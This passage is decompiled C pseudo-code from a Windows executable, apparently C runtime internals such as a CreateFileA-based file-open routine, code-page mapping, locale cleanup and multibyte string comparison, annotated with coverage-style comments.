  *(int *)v5 = 12;
  v6 = -1;
  return v6;
}


int __cdecl sub_40910f(int a1, int a2)
{
  int v1;
  int v2;
  int v3;
  int var_8;

  var_8 = 0;
  v1 = sub_40b8cd(a1, a2,&var_8);
  if (v1 != 0 || var_8 == 0) {
    // never ran
    return v1;
  }
  v2 = sub_402f63();
  if (v2 == 0) {
    // never ran
    return v1;
  }
  v3 = sub_402f63();
  *(int *)v3 = var_8;
  return v1;
}


int __cdecl sub_4091eb(int a1)
{
  int v1;
  int v2;

  if (a1 != -2) {
    // never ran
    if (a1 >= 0 && (*(_DWORD *)&dword_51a1f4) > (unsigned int)a1) {
      return (int)*(char *)(*(int *)((a1 >> 5) * 4 + (int)&dword_51a200) + ((a1 & 0x1f) << 6) + 4) & 0x40;
    }
    v1 = sub_402f63();
    *(int *)v1 = 9;
    sub_403248();
    return 0;
  }
  v2 = sub_402f63();
  *(int *)v2 = 9;
  return 0;
}


int __cdecl sub_409241(int a1)
{

  if (a1 == 932) {
    // never ran
    return 1041;
  }
  if (a1 == 936) {
    // never ran
    return 2052;
  }
  if (a1 == 949) {
    // never ran
    return 1042;
  }
  if (a1 == 950) {
    // never ran
    return 1028;
  }
  return 0;
}


__int64 __cdecl sub_409270(int a1)
{
  int v1;
  __int64 v2;
  int v3;
  int v4;
  int v5;
  unsigned __int8 v6;
  int v7;
  int v8;
  unsigned __int8 v9;

  v1 = a1 + 28;
  v2 = sub_406850(v1, 0, 257);
  *(int *)(a1 + 4) = 0;
  *(int *)(a1 + 8) = 0;
  *(int *)(a1 + 12) = 0;
  *(int *)(a1 + 16) = 0;
  *(int *)(a1 + 20) = 0;
  *(int *)(a1 + 24) = 0;
  v3 = (int)&byte_4126c8 - a1;
  v4 = (int)((unsigned __int64)v2 >> 32);
  for (v5 = 257; v5 != 0; v5--) {
    // never ran
    v6 = *(_BYTE *)(v3 + v1);
    *(_BYTE *)v1 = v6;
    v1++;
    v4 = (unsigned int)v4 & 0xffffff00U | (unsigned int)v6;
  }
  v7 = a1 + 285;
  for (v8 = 256; v8 != 0; v8--) {
    // never ran
    v9 = *(_BYTE *)(v7 + v3);
    *(_BYTE *)v7 = v9;
    v7++;
    v4 = (unsigned int)v4 & 0xffffff00U | (unsigned int)v9;
  }
  return CONCAT44((unsigned int)v4,(unsigned int)v7);
}


void __cdecl sub_409a4d(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;

  v1 = *(int *)(a1 + 188);
  if (v1 != 0 && v1 != (int)&dword_412ed8) {
    // never ran
    v2 = *(int *)(a1 + 176);
    if (v2 != 0 && *(int *)v2 == 0) {
      v3 = *(int *)(a1 + 184);
      if (v3 != 0 && *(int *)v3 == 0) {
        sub_403258(v3);
        sub_40ca11(*(int *)(a1 + 188));
      }
      v4 = *(int *)(a1 + 180);
      if (v4 != 0 && *(int *)v4 == 0) {
        sub_403258(v4);
        sub_40c9a8(*(int *)(a1 + 188));
      }
      sub_403258(*(int *)(a1 + 176));
      sub_403258(*(int *)(a1 + 188));
    }
  }
  v5 = *(int *)(a1 + 192);
  if (v5 != 0 && *(int *)v5 == 0) {
    // never ran
    sub_403258(*(int *)(a1 + 196) - 254);
    sub_403258(*(int *)(a1 + 204) - 128);
    sub_403258(*(int *)(a1 + 208) - 128);
    sub_403258(*(int *)(a1 + 192));
  }
  v6 = *(int *)(a1 + 212);
  if (v6 != (int)&off_412bf0 && *(int *)(v6 + 180) == 0) {
    // never ran
    sub_40c631(v6);
    sub_403258(*(int *)(a1 + 212));
  }
  v7 = a1 + 80;
  for (v8 = 6; v8 != 0; v8--) {
    // never ran
    if (*(int *)(v7 - 8) != (int)&byte_412bec) {
      v9 = *(int *)v7;
      if (v9 != 0 && *(int *)v9 == 0) {
        sub_403258(v9);
      }
    }
    if (*(int *)(v7 - 4) != 0) {
      v10 = *(int *)(v7 + 4);
      if (v10 != 0 && *(int *)v10 == 0) {
        sub_403258(v10);
      }
    }
    v7 += 16;
  }
  sub_403258(a1);
  return;
}


int __cdecl sub_409b98(int a1, int a2)
{
  int v1;

  if (a2 == 0 || a1 == 0) {
    // never ran
    return 0;
  }
  v1 = *(int *)a1;
  if (v1 != a2) {
    // never ran
    *(int *)a1 = a2;
    sub_409925();
    if (v1 != 0) {
      sub_4099b4();
      if (*(int *)v1 == 0 && v1 != (int)&byte_412d58) {
        sub_409a4d(v1);
      }
    }
  }
  return a2;
}


int __cdecl sub_409c52(void)
{

  return sub_407cde(12);
}


int __cdecl sub_409dd0(unsigned __int8 a1, int a2)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  unsigned __int16 v1;
  int v2;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a2);
  v1 = *(_WORD *)(*(int *)(frame.f_0 + 200) + (unsigned int)a1 * 2);
  if (frame.f_c == 0) {
    // never ran
    return (unsigned __int16)(v1 & 0x8000);
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return (unsigned __int16)(v1 & 0x8000);
}


int __cdecl sub_409e08(unsigned __int8 a1)
{

  return sub_409dd0(a1, 0);
}


int __cdecl sub_409eb5(int a1, int a2, int a3, unsigned int a4, int a5, unsigned __int8 a6)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int file_handle;
  unsigned int v12;
  int v13;
  int v14;
  int v15;
  int file_handle2;
  int v17;
  int v18;
  int error_code;
  int v20;
  int file_type;
  int v22;
  int v23;
  int error_code2;
  int v25;
  int v26;
  int v27;
  int v28;
  int v29;
  unsigned __int8 v30;
  unsigned __int8 v31;
  int v32;
  int v33;
  unsigned __int8 v34;
  int v35;
  int v36;
  int v37;
  int v38;
  int v39;
  int v40;
  int v41;
  int v42;
  int v43;
  int v44;
  unsigned int v45;
  int v46;
  int v47;
  unsigned int v48;
  int v49;
  __int64 v50;
  int v51;
  __int64 v52;
  int v53;
  int v54;
  __int64 v55;
  int v56;
  __int64 v57;
  int v58;
  int v59;
  unsigned __int16 v60;
  int v61;
  int v62;
  int v63;
  int v64;
  int v65;
  unsigned __int8 v66;
  int v67;
  int v68;
  int v69;
  int v70;
  int v71;
  int v72;
  int v73;
  int v74;
  unsigned __int8 v75;
  unsigned __int8 v76;
  unsigned __int8 v77;
  int v78;
  int v79;
  unsigned __int8 v80;
  unsigned __int8 v81;
  int v82;
  int v83;
  int v84;
  int v85;
  int v86;
  int file_handle3;
  int v88;
  int error_code3;
  int v90;
  int v91;
  int v92;
  int v93;
  int v94;
  int v95;
  int v96;
  int v97;
  int v98;
  int v99;
  _BYTE var_5C [88];

  *(int *)((int)var_5C + 0x34) = 0;
  *(_BYTE *)((int)var_5C + 0x56) = 0;
  *(int *)((int)var_5C + 0x50) = 0;
  *(int *)((int)var_5C + 0x28) = 12;
  *(int *)((int)var_5C + 0x2c) = 0;
  if ((a4 & 0x80) == 0) {
    // never ran
    *(int *)((int)var_5C + 0x30) = 1;
    *(_BYTE *)((int)var_5C + 0x57) = 0;
  }
  else {
    // never ran
    *(int *)((int)var_5C + 0x30) = 0;
    *(_BYTE *)((int)var_5C + 0x57) = 16;
  }
  *(int *)((int)var_5C + 0x1c) = (int)var_5C + 0x34;
  v1 = sub_40d602((int)var_5C + 0x34);
  if (v1 != 0) {
    // never ran
    *(int *)((int)var_5C + 0x1c) = 0;
    *(int *)((int)var_5C + 0x18) = 0;
    *(int *)((int)var_5C + 0x14) = 0;
    *(int *)((int)var_5C + 0x10) = 0;
    *(int *)((int)var_5C + 0xc) = 0;
    sub_4031f6();
  }
  if ((a4 & 0x8000) == 0 && ((a4 & 0x74000) != 0 || *(int *)((int)var_5C + 0x34) != 32768)) {
    // never ran
    *(_BYTE *)((int)var_5C + 0x57) |= 128;
  }
  v2 = (int)a4 & 3;
  if (v2 == 0) {
    // never ran
    *(int *)((int)var_5C + 0x4c) = -0x80000000;
  }
  else {
    // never ran
    if (v2 == 1) {
      if ((a4 & 8) == 0 || (a4 & 0x70000) == 0) {
        *(int *)((int)var_5C + 0x4c) = 0x40000000;
        goto LABEL_409f77;
      }
    }
    else if (v2 != 2) {
      goto LABEL_409f37;
    }
    *(int *)((int)var_5C + 0x4c) = -0x40000000;
  }
LABEL_409f77:
  *(int *)((int)var_5C + 0x1c) = 16;
  if (a5 == 16) {
    // never ran
    *(int *)((int)var_5C + 0x44) = 0;
  }
  else {
    // never ran
    if (a5 == 32) {
      *(int *)((int)var_5C + 0x44) = 1;
    }
    else if (a5 == 48) {
      *(int *)((int)var_5C + 0x44) = 2;
    }
    else if (a5 == 64) {
      *(int *)((int)var_5C + 0x44) = 3;
    }
    else {
      if (a5 != 128) {
        goto LABEL_409f37;
      }
      *(int *)((int)var_5C + 0x44) = (unsigned int)(*(int *)((int)var_5C + 0x4c) == -0x80000000);
    }
  }
  v3 = (int)a4 & 0x700;
  if (v3 > 1024) {
    // never ran
    if (v3 != 1280) {
      if (v3 == 1536) {
        goto LABEL_40a039;
      }
      if (v3 != 1792) {
        goto LABEL_40a019;
      }
    }
    *(int *)((int)var_5C + 0x40) = 1;
    goto LABEL_40a049;
  }
  if (v3 == 1024 || v3 == 0) {
    // never ran
    *(int *)((int)var_5C + 0x40) = 3;
    goto LABEL_40a049;
  }
  if (v3 == 256) {
    // never ran
    *(int *)((int)var_5C + 0x40) = 4;
    goto LABEL_40a049;
  }
  if (v3 != 512) {
    // never ran
    if (v3 != 768) {
      goto LABEL_40a019;
    }
    *(int *)((int)var_5C + 0x40) = 2;
    goto LABEL_40a049;
  }
LABEL_40a039:
  *(int *)((int)var_5C + 0x40) = 5;
  goto LABEL_40a049;
LABEL_40a019:
  v4 = sub_402f76();
  *(int *)v4 = 0;
  *(int *)a1 = -1;
  v5 = sub_402f63();
  *(int *)((int)var_5C + 0x18) = 22;
  *(int *)v5 = 22;
  sub_403248();
  v6 = 22;
  return v6;
LABEL_40a049:
  *(int *)((int)var_5C + 0x48) = 128;
  if ((a4 & 0x100) != 0 && (char)(~(char)dword_5197a4 & (char)a6) >= 0) {
    // never ran
    *(int *)((int)var_5C + 0x48) = 1;
  }
  if ((a4 & 0x40) != 0) {
    // never ran
    *(int *)((int)var_5C + 0x48) |= 67108864;
    *(int *)((int)var_5C + 0x4c) |= 65536;
    *(int *)((int)var_5C + 0x44) |= 4;
  }
  if ((a4 & 0x1000) != 0) {
    // never ran
    *(int *)((int)var_5C + 0x48) |= 256;
  }
  if ((a4 & 0x20) == 0) {
    // never ran
    if ((a4 & 0x10) != 0) {
      *(int *)((int)var_5C + 0x48) |= 0x10000000;
    }
  }
  else {
    // never ran
    *(int *)((int)var_5C + 0x48) |= 0x8000000;
  }
  v7 = sub_40b131();
  *(int *)a1 = v7;
  if (v7 != -1) {
    // never ran
    *(__int64 *)((int)var_5C + 0x14) = *(_DWORD *)((int)var_5C + 0x48);
    *(int *)a2 = 1;
    v8 = *(int *)((int)var_5C + 0x40);
    *(int *)((int)var_5C + 0x10) = v8;
    *(int *)((int)var_5C + 0xc) = (int)var_5C + 0x28;
    v9 = *(int *)((int)var_5C + 0x44);
    *(int *)((int)var_5C + 8) = v9;
    v10 = *(int *)((int)var_5C + 0x4c);
    *(int *)((int)var_5C + 4) = v10;
    *(int *)var_5C = a3;
    file_handle = CreateFileA(a3, v10, v9,(int)var_5C + 0x28, v8,*(int *)((int)var_5C + 0x14),*(int *)((int)var_5C + 0x18));
    *(int *)((int)var_5C + 0x38) = file_handle;
    if (file_handle == -1) {
      v12 = *(_DWORD *)((int)var_5C + 0x4c);
      if ((v12 & 0xc0000000U) == -0x40000000 && (a4 & 1) != 0) {
        v13 = (int)v12 & 0x7fffffff;
        *(int *)((int)var_5C + 0x4c) = v13;
        *(__int64 *)((int)var_5C + 0x14) = *(_DWORD *)((int)var_5C + 0x48);
        v14 = *(int *)((int)var_5C + 0x40);
        *(int *)((int)var_5C + 0x10) = v14;
        *(int *)((int)var_5C + 0xc) = (int)var_5C + 0x28;
        v15 = *(int *)((int)var_5C + 0x44);
        *(int *)((int)var_5C + 8) = v15;
        *(int *)((int)var_5C + 4) = v13;
        *(int *)var_5C = a3;
        file_handle2 = CreateFileA(a3, v13, v15,(int)var_5C + 0x28, v14,*(int *)((int)var_5C + 0x14),*(int *)((int)var_5C + 0x18));
        *(int *)((int)var_5C + 0x38) = file_handle2;
        if (file_handle2 != -1) {
          goto LABEL_40a171;
        }
      }
      v17 = *(int *)a1;
      v18 = *(int *)((v17 >> 5) * 4 + (int)&dword_51a200) + ((v17 & 0x1f) << 6) + 4;
      *(_BYTE *)v18 &= 254;
      error_code = GetLastError();
      *(int *)((int)var_5C + 0x18) = error_code;
      sub_402f89(error_code);
      goto LABEL_40a161;
    }
LABEL_40a171:
    v20 = *(int *)((int)var_5C + 0x38);
    *(int *)((int)var_5C + 0x18) = v20;
    file_type = GetFileType(v20);
    if (file_type == 0) {
      v22 = *(int *)a1;
      v23 = *(int *)((v22 >> 5) * 4 + (int)&dword_51a200) + ((v22 & 0x1f) << 6) + 4;
      *(_BYTE *)v23 &= 254;
      error_code2 = GetLastError();
      *(int *)((int)var_5C + 0x18) = error_code2;
      sub_402f89(error_code2);
      v25 = *(int *)((int)var_5C + 0x38);
      *(int *)((int)var_5C + 0x18) = v25;
      CloseHandle(v25);
      if (error_code2 != 0) {
        goto LABEL_40a162;
      }
      v26 = sub_402f63();
      *(int *)v26 = 13;
      goto LABEL_40a162;
    }
    if (file_type != 2) {
      if (file_type == 3) {
        *(_BYTE *)((int)var_5C + 0x57) |= 8;
      }
    }
    else {
      *(_BYTE *)((int)var_5C + 0x57) |= 64;
    }
    v27 = *(int *)((int)var_5C + 0x38);
    *(int *)((int)var_5C + 0x18) = v27;
    v28 = *(int *)a1;
    *(int *)((int)var_5C + 0x14) = v28;
    sub_40aefb(v28, v27);
    v29 = *(int *)a1;
    v30 = *(_BYTE *)((int)var_5C + 0x57);
    v31 = (unsigned __int8)(v30 | 1);
    *(_BYTE *)(*(int *)((v29 >> 5) * 4 + (int)&dword_51a200) + ((v29 & 0x1f) << 6) + 4) = v31;
    v32 = *(int *)a1;
    v33 = *(int *)((v32 >> 5) * 4 + (int)&dword_51a200) + ((v32 & 0x1f) << 6) + 36;
    *(_BYTE *)v33 &= 128;
    v34 = (unsigned __int8)(v30 & 0x48);
    *(_BYTE *)((int)var_5C + 0x55) = v34;
    *(_BYTE *)((int)var_5C + 0x57) = v31;
    if (v34 == 0) {
      if ((char)v30 > -1) {
        goto LABEL_40a4d7;
      }
      if ((a4 & 2) != 0) {
        *(int *)((int)var_5C + 0x18) = 2;
        *(int *)((int)var_5C + 0x14) = -1;
        v35 = *(int *)a1;
        *(int *)((int)var_5C + 0x10) = v35;
        v36 = sub_40d4d2(v35,-1, 2);
        if (v36 != -1) {
          *(int *)((int)var_5C + 0x18) = 1;
          *(int *)((int)var_5C + 0x14) = (int)var_5C + 0x54;
          v37 = *(int *)a1;
          *(int *)((int)var_5C + 0x10) = v37;
          *(_BYTE *)((int)var_5C + 0x54) = 0;
          v38 = sub_40cf1b(v37,(int)var_5C + 0x54, 1);
          if (v38 == 0 && *(_BYTE *)((int)var_5C + 0x54) == 26) {
            v39 = v36 >> 31;
            *(int *)((int)var_5C + 0x18) = v39;
            *(int *)((int)var_5C + 0x14) = v36;
            v40 = *(int *)a1;
            *(int *)((int)var_5C + 0x10) = v40;
            v41 = sub_40cd65(v40, v36, v39);
            if (v41 == -1) {
              goto LABEL_40a256;
            }
          }
          *(int *)((int)var_5C + 0x18) = 0;
          *(int *)((int)var_5C + 0x14) = 0;
          v42 = *(int *)a1;
          *(int *)((int)var_5C + 0x10) = v42;
          v43 = sub_40d4d2(v42, 0, 0);
          if (v43 == -1) {
            goto LABEL_40a256;
          }
        }
        else {
          v44 = sub_402f76();
          if (*(int *)v44 != 131) {
            goto LABEL_40a256;
          }
        }
      }
    }
    if (*(char *)((int)var_5C + 0x57) <= -1) {
      if ((a4 & 0x74000) == 0) {
        v45 = *(_DWORD *)((int)var_5C + 0x34) & 0x74000;
        if (v45 != 0) {
          a4 |= v45;
        }
        else {
          a4 |= 16384;
        }
      }
      v46 = (int)a4 & 0x74000;
      if (v46 == 16384) {
        *(_BYTE *)((int)var_5C + 0x56) = 0;
      }
      else {
        if (v46 == 65536 || v46 == 0x14000) {
          if ((a4 & 0x301) != 769) {
            goto LABEL_40a31e;
          }
        }
        else if (v46 != 131072 && v46 != 0x24000) {
          if (v46 != 262144 && v46 != 0x44000) {
            goto LABEL_40a31e;
          }
          *(_BYTE *)((int)var_5C + 0x56) = 1;
          goto LABEL_40a31e;
        }
        *(_BYTE *)((int)var_5C + 0x56) = 2;
      }
LABEL_40a31e:
      if ((a4 & 0x70000) != 0) {
        *(int *)((int)var_5C + 0x3c) = 0;
        if ((unsigned __int8)(*(_BYTE *)((int)var_5C + 0x57) & 0x40) == 0) {
          v47 = (int)(*(int *)((int)var_5C + 0x4c) & 0xc0000000U);
          if (v47 == 0x40000000) {
            v48 = *(_DWORD *)((int)var_5C + 0x40);
            if (v48 == 0) {
              goto LABEL_40a4d7;
            }
            if (v48 < 3) {
              goto LABEL_40a37c;
            }
            if (v48 > 4) {
              goto LABEL_40a373;
            }
            *(int *)((int)var_5C + 0x18) = 2;
            *(int *)((int)var_5C + 0x14) = 0;
            *(int *)((int)var_5C + 0x10) = 0;
            v49 = *(int *)a1;
            *(int *)((int)var_5C + 0xc) = v49;
            v50 = sub_40ab97(v49, 0, 0, 2);
            if (((int)v50 | (int)((unsigned __int64)v50 >> 32)) == 0) {
              goto LABEL_40a37c;
            }
            *(int *)((int)var_5C + 0x18) = 0;
            *(int *)((int)var_5C + 0x14) = 0;
            *(int *)((int)var_5C + 0x10) = 0;
            v51 = *(int *)a1;
            *(int *)((int)var_5C + 0xc) = v51;
            v52 = sub_40ab97(v51, 0, 0, 0);
            v53 = (int)v52 & (int)((unsigned __int64)v52 >> 32);
          }
          else {
            if (v47 != -0x80000000) {
              if (v47 != -0x40000000) {
                goto LABEL_40a4d7;
              }
              v48 = *(_DWORD *)((int)var_5C + 0x40);
              if (v48 == 0) {
                goto LABEL_40a4d7;
              }
              if (v48 < 3) {
                goto LABEL_40a37c;
              }
              if (v48 >= 5) {
                goto LABEL_40a373;
              }
              *(int *)((int)var_5C + 0x18) = 2;
              *(int *)((int)var_5C + 0x14) = 0;
              *(int *)((int)var_5C + 0x10) = 0;
              v54 = *(int *)a1;
              *(int *)((int)var_5C + 0xc) = v54;
              v55 = sub_40ab97(v54, 0, 0, 2);
              if (((int)v55 | (int)((unsigned __int64)v55 >> 32)) == 0) {
                goto LABEL_40a37c;
              }
              *(int *)((int)var_5C + 0x18) = 0;
              *(int *)((int)var_5C + 0x14) = 0;
              *(int *)((int)var_5C + 0x10) = 0;
              v56 = *(int *)a1;
              *(int *)((int)var_5C + 0xc) = v56;
              v57 = sub_40ab97(v56, 0, 0, 0);
              if (((int)v57 & (int)((unsigned __int64)v57 >> 32)) == -1) {
                goto LABEL_40a256;
              }
            }
            *(int *)((int)var_5C + 0x18) = 3;
            *(int *)((int)var_5C + 0x14) = (int)var_5C + 0x3c;
            v58 = *(int *)a1;
            *(int *)((int)var_5C + 0x10) = v58;
            v59 = sub_40cf1b(v58,(int)var_5C + 0x3c, 3);
            if (v59 == -1) {
              goto LABEL_40a256;
            }
            if (v59 != 2) {
              if (v59 != 3) {
                goto LABEL_40a499;
              }
              if (*(int *)((int)var_5C + 0x3c) == 0xbfbbef) {
                *(_BYTE *)((int)var_5C + 0x56) = 1;
                goto LABEL_40a4d7;
              }
            }
            v60 = (unsigned __int16)*(int *)((int)var_5C + 0x3c);
            if (v60 == 65534) {
              v61 = *(int *)a1;
              *(int *)((int)var_5C + 0x18) = v61;
              sub_406a69(v61);
              v62 = sub_402f63();
              *(int *)((int)var_5C + 0x18) = 22;
              *(int *)v62 = 22;
              *(int *)((int)var_5C + 0x50) = 22;
              goto LABEL_40a5d6;
            }
            if (v60 == 0xfeff) {
              *(int *)((int)var_5C + 0x18) = 0;
              *(int *)((int)var_5C + 0x14) = 2;
              v63 = *(int *)a1;
              *(int *)((int)var_5C + 0x10) = v63;
              v64 = sub_40d4d2(v63, 2, 0);
              if (v64 == -1) {
                goto LABEL_40a256;
              }
              *(_BYTE *)((int)var_5C + 0x56) = 2;
              goto LABEL_40a4d7;
            }
LABEL_40a499:
            *(int *)((int)var_5C + 0x18) = 0;
            *(int *)((int)var_5C + 0x14) = 0;
            v65 = *(int *)a1;
            *(int *)((int)var_5C + 0x10) = v65;
            v53 = sub_40d4d2(v65, 0, 0);
          }
          if (v53 != -1) {
            goto LABEL_40a4d7;
          }
          goto LABEL_40a256;
LABEL_40a373:
          if (v48 != 5) {
            goto LABEL_40a4d7;
          }
LABEL_40a37c:
          v66 = *(_BYTE *)((int)var_5C + 0x56);
          if (v66 == 1) {
            *(int *)((int)var_5C + 0x3c) = 0xbfbbef;
            *(int *)((int)var_5C + 0x18) = 3;
          }
          else {
            if (v66 != 2) {
              goto LABEL_40a4d7;
            }
            *(int *)((int)var_5C + 0x3c) = 0xfeff;
            *(int *)((int)var_5C + 0x18) = 2;
          }
          v67 = *(int *)((int)var_5C + 0x18);
          v68 = 0;
          do {
            v69 = v67 - v68;
            *(int *)((int)var_5C + 0x18) = v69;
            v70 = (int)var_5C + v68 + 60;
            *(int *)((int)var_5C + 0x14) = v70;
            v71 = *(int *)a1;
            *(int *)((int)var_5C + 0x10) = v71;
            v72 = sub_405813(v71, v70, v69);
            if (v72 == -1) {
              goto LABEL_40a256;
            }
            v68 += v72;
          } while (v68 < v67);
        }
      }
    }
LABEL_40a4d7:
    v73 = *(int *)a1;
    v74 = *(int *)((v73 >> 5) * 4 + (int)&dword_51a200) + ((v73 & 0x1f) << 6) + 36;
    v75 = *(_BYTE *)v74;
    v76 = (unsigned __int8)(v75 ^ *(_BYTE *)((int)var_5C + 0x56));
    v77 = (unsigned __int8)(v75 ^ v76 & 0x7f);
    *(_BYTE *)v74 = v77;
    v78 = *(int *)a1;
    v79 = *(int *)((v78 >> 5) * 4 + (int)&dword_51a200) + ((v78 & 0x1f) << 6) + 36;
    v80 = (unsigned __int8)((unsigned __int8)(a4 >> 16) << 7 | *(_BYTE *)v79 & 0x7f);
    v81 = *(_BYTE *)((int)var_5C + 0x55);
    *(_BYTE *)v79 = v80;
    if (v81 == 0 && (a4 & 8) != 0) {
      v82 = *(int *)a1;
      v83 = *(int *)((v82 >> 5) * 4 + (int)&dword_51a200) + ((v82 & 0x1f) << 6) + 4;
      *(_BYTE *)v83 |= 32;
    }
    if ((*(int *)((int)var_5C + 0x4c) & 0xc0000000U) != -0x40000000 || (a4 & 1) == 0) {
      goto LABEL_40a5d6;
    }
    v84 = *(int *)((int)var_5C + 0x38);
    *(int *)((int)var_5C + 0x18) = v84;
    CloseHandle(v84);
    *(__int64 *)((int)var_5C + 0x14) = *(_DWORD *)((int)var_5C + 0x48);
    *(int *)((int)var_5C + 0x10) = 3;
    *(int *)((int)var_5C + 0xc) = (int)var_5C + 0x28;
    v85 = *(int *)((int)var_5C + 0x44);
    *(int *)((int)var_5C + 8) = v85;
    v86 = *(int *)((int)var_5C + 0x4c) & 0x7fffffff;
    *(int *)((int)var_5C + 4) = v86;
    *(int *)var_5C = a3;
    file_handle3 = CreateFileA(a3, v86, v85,(int)var_5C + 0x28, 3,*(int *)((int)var_5C + 0x14),*(int *)((int)var_5C + 0x18));
    if (file_handle3 != -1) {
      v88 = *(int *)a1;
      *(int *)(((v88 & 0x1f) << 6) + *(int *)((v88 >> 5) * 4 + (int)&dword_51a200)) = file_handle3;
      goto LABEL_40a5d6;
    }
    error_code3 = GetLastError();
    *(int *)((int)var_5C + 0x18) = error_code3;
    sub_402f89(error_code3);
    v90 = *(int *)a1;
    v91 = *(int *)((v90 >> 5) * 4 + (int)&dword_51a200) + ((v90 & 0x1f) << 6) + 4;
    *(_BYTE *)v91 &= 254;
    v92 = *(int *)a1;
    *(int *)((int)var_5C + 0x14) = v92;
    sub_40af7c(v92);
    goto LABEL_40a161;
LABEL_40a256:
    v93 = *(int *)a1;
    *(int *)((int)var_5C + 0x18) = v93;
    sub_406a69(v93);
LABEL_40a161:
LABEL_40a162:
    v94 = sub_402f63();
    *(int *)((int)var_5C + 0x50) = *(int *)v94;
LABEL_40a5d6:
    v6 = *(int *)((int)var_5C + 0x50);
  }
  else {
    // never ran
    v95 = sub_402f76();
    *(int *)v95 = 0;
    *(int *)a1 = -1;
    v96 = sub_402f63();
    *(int *)v96 = 24;
    v97 = sub_402f63();
    v6 = *(int *)v97;
  }
  return v6;
LABEL_409f37:
  v98 = sub_402f76();
  *(int *)v98 = 0;
  *(int *)a1 = -1;
  v99 = sub_402f63();
  *(int *)((int)var_5C + 0x1c) = 22;
  *(int *)v99 = 22;
  sub_403248();
  return 22;
}


void __cdecl sub_40a67f(int a1, int a2, int a3)
{
  int v1;
  int v2;

  if (*(int *)(a1 - 28) == a3) {
    // never ran
    return;
  }
  if (*(int *)(a1 - 32) != a3) {
    // never ran
    v1 = *(int *)a2;
    v2 = *(int *)((v1 >> 5) * 4 + (int)&dword_51a200) + ((v1 & 0x1f) << 6) + 4;
    *(_BYTE *)v2 &= 254;
  }
  sub_40b10a(*(int *)a2);
  return;
}


int __cdecl sub_40a6ad(void)
{

  return sub_40a5e9();
}


int __cdecl sub_40a6cd(int a1, int a2, int a3, int a4)
{
  typedef struct {
    unsigned __int8 unknown_0[4];
    int f_4;
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  unsigned __int8 v2;
  int v3;
  int v4;
  int v5;
  unsigned __int8 v6;
  unsigned __int16 v7;
  unsigned __int8 v8;
  int v9;
  unsigned __int8 v10;
  unsigned __int16 v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  int v18;
  int v19;
  int v20;
  int v21;
  int v22;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a4);
  if (a3 != 0) {
    // never ran
    v1 = frame.f_4;
    if (*(int *)(v1 + 8) != 0) {
      if (a1 != 0) {
        if (a2 != 0) {
          while (a3 != 0) {
            v2 = *(_BYTE *)a1;
            v3 = a3 - 1;
            v4 = a1 + 1;
            if ((unsigned __int8)(*(_BYTE *)((unsigned int)v2 + v1 + 29) & 4) == 0) {
              v5 = v2 + v1;
              if ((unsigned __int8)(*(_BYTE *)(v5 + 29) & 0x10) != 0) {
                v2 = *(_BYTE *)(v5 + 285);
              }
            }
            else {
              if (v3 == 0) {
                v6 = *(_BYTE *)a2;
                if ((unsigned __int8)(*(_BYTE *)((unsigned int)v6 + v1 + 29) & 4) != 0) {
                  break;
                }
                v7 = 0;
                goto LABEL_40a890;
              }
              v8 = *(_BYTE *)v4;
              if (v8 != 0) {
                v7 = (unsigned __int16)((unsigned __int16)v2 << 8 | (unsigned __int16)v8);
                v4 = a1 + 2;
                if (v7 < *(_WORD *)(v1 + 16) || *(_WORD *)(v1 + 18) < v7) {
                  if (v7 < *(_WORD *)(v1 + 22) || *(_WORD *)(v1 + 24) < v7) {
                    goto LABEL_40a820;
                  }
                  v7 += *(_WORD *)(v1 + 26);
                  goto LABEL_40a820;
                }
                v7 += *(_WORD *)(v1 + 20);
                goto LABEL_40a820;
              }
              v2 = 0;
            }
            v7 = v2;
LABEL_40a820:
            v6 = *(_BYTE *)a2;
            v9 = a2 + 1;
            if ((unsigned __int8)(*(_BYTE *)((unsigned int)v6 + v1 + 29) & 4) != 0) {
              if (v3 != 0) {
                v10 = *(_BYTE *)v9;
                v3 = a3 - 2;
                if (v10 != 0) {
                  v11 = (unsigned __int16)((unsigned __int16)v6 << 8 | (unsigned __int16)v10);
                  a2 += 2;
                  if (v11 < *(_WORD *)(v1 + 16) || *(_WORD *)(v1 + 18) < v11) {
                    if (v11 < *(_WORD *)(v1 + 22) || *(_WORD *)(v1 + 24) < v11) {
                      a3 = v3;
                      a1 = v4;
                      goto LABEL_40a897;
                    }
                    a3 = v3;
                    a1 = v4;
                    v11 += *(_WORD *)(v1 + 26);
                    goto LABEL_40a897;
                  }
                  a3 = v3;
                  a1 = v4;
                  v11 += *(_WORD *)(v1 + 20);
                  goto LABEL_40a897;
                }
              }
              v6 = 0;
              goto LABEL_40a893;
            }
            v12 = v6 + v1;
            a2 = v9;
            if ((unsigned __int8)(*(_BYTE *)(v12 + 29) & 0x10) != 0) {
              v6 = *(_BYTE *)(v12 + 285);
            }
LABEL_40a890:
            v9 = a2;
LABEL_40a893:
            a3 = v3;
            a1 = v4;
            a2 = v9;
            v11 = v6;
LABEL_40a897:
            if (v11 != v7) {
              v13 = ((v11 < v7) << 1) - 1;
              if (frame.f_c == 0) {
                return v13;
              }
              v14 = frame.f_8 + 112;
              *(int *)v14 &= 0xfffffffdU;
              return v13;
            }
            if (v7 == 0) {
              break;
            }
          }
          if (frame.f_c != 0) {
            v15 = frame.f_8 + 112;
            *(int *)v15 &= 0xfffffffdU;
          }
          v13 = 0;
        }
        else {
          v16 = sub_402f63();
          *(int *)v16 = 22;
          sub_403248();
          if (frame.f_c != 0) {
            v17 = frame.f_8 + 112;
            *(int *)v17 &= 0xfffffffdU;
          }
          v13 = 0x7fffffff;
        }
        return v13;
      }
      v18 = sub_402f63();
      *(int *)v18 = 22;
      sub_403248();
      if (frame.f_c != 0) {
        v19 = frame.f_8 + 112;
        *(int *)v19 &= 0xfffffffdU;
      }
      return 0x7fffffff;
    }
    v20 = sub_40d711(a1, a2, a3);
    if (frame.f_c == 0) {
      return v20;
    }
    v21 = frame.f_8 + 112;
